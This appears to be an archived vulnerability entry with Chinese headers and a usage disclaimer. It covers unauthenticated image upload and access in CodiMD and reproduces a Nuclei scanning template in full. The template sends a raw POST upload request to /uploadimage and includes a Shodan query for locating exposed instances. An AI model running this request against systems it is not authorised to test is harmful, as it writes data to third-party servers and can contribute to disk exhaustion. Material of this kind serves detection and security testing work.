---
title: 'codimd-unauth-file-upload: CodiMD - File Upload'
cve: ''
severity: 中危
type: ''
vendor: ''
product: CodiMD
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/codimd-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/y1rcgDkUJ96H03muqvRSyQ1RsB2zRHxg_K3XfVa5ZVw5rAkSwbZ4gN-qzZAhtB3j6uo5wj8b0NUHCnpPjkvakOk
references:
- https://github.com/hackmdio/codimd/issues/1910
- https://pulsesecurity.co.nz/advisories/codimd-missing-image-access-controls
- https://github.com/hackmdio/codimd/security/advisories/GHSA-2764-jppc-p2hm
- https://pentest-tools.com/vulnerabilities-exploits/codimd-file-upload_26061
- https://docs.escape.tech/documentation/reference/vulnerabilities/codimd_unauth_file_upload/
- https://nvd.nist.gov/vuln/detail/CVE-2025-46654
---

# codimd-unauth-file-upload: CodiMD - File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y1rcgDkUJ96H03muqvRSyQ1RsB2zRHxg_K3XfVa5ZVw5rAkSwbZ4gN-qzZAhtB3j6uo5wj8b0NUHCnpPjkvakOk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：CodiMD
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CodiMD does not require valid authentication to access uploaded images or to upload new image data. An attacker who can determine an uploaded image's URL can gain unauthorised access to uploaded image data, or can create a denial of service condition by exhausting all available disk space.

## PoC

```yaml
id: codimd-unauth-file-upload

info:
  name: CodiMD - File Upload
  author: denandz,PulseSecurity.co.nz
  severity: medium
  description: |
    CodiMD does not require valid authentication to access uploaded images or to upload new image data. An attacker who can determine an uploaded image's URL can gain unauthorised access to uploaded image data, or can create a denial of service condition by exhausting all available disk space.
  reference:
    - https://github.com/hackmdio/codimd/security/advisories/GHSA-2764-jppc-p2hm
    - https://pulsesecurity.co.nz/advisories/codimd-missing-image-access-controls
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"CodiMD"
  tags: file-upload,intrusive,codimd,vuln

http:
  - raw:
      - |
        POST /uploadimage HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=---------------------------92633278134516118923780781161

        -----------------------------92633278134516118923780781161
        Content-Disposition: form-data; name="image"; filename="{{randstr}}.gif"
        Content-Type: image/gif

        {{base64_decode("R0lGODlhAQABAIABAP///wAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==")}}
        -----------------------------92633278134516118923780781161--

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '"link":".*?.gif"'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"link":"(.*)"'
# digest: 4a0a0047304502200470a999a65a4a9c08ef0d5b49eab2f1b7ea4690d91f9517ce9a10698da4ed73022100910a807234d038a82d7a67c71c120b1c60ac3f97957e7b2f31ab3eb588f208a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_codimd-unauth-file-upload-codimd-file-upload.yaml`](../../pocs/2025/2025_codimd-unauth-file-upload-codimd-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/codimd-file-upload.yaml
- https://github.com/hackmdio/codimd/issues/1910
- https://pulsesecurity.co.nz/advisories/codimd-missing-image-access-controls
- https://github.com/hackmdio/codimd/security/advisories/GHSA-2764-jppc-p2hm
- https://pentest-tools.com/vulnerabilities-exploits/codimd-file-upload_26061
- https://docs.escape.tech/documentation/reference/vulnerabilities/codimd_unauth_file_upload/
- https://nvd.nist.gov/vuln/detail/CVE-2025-46654
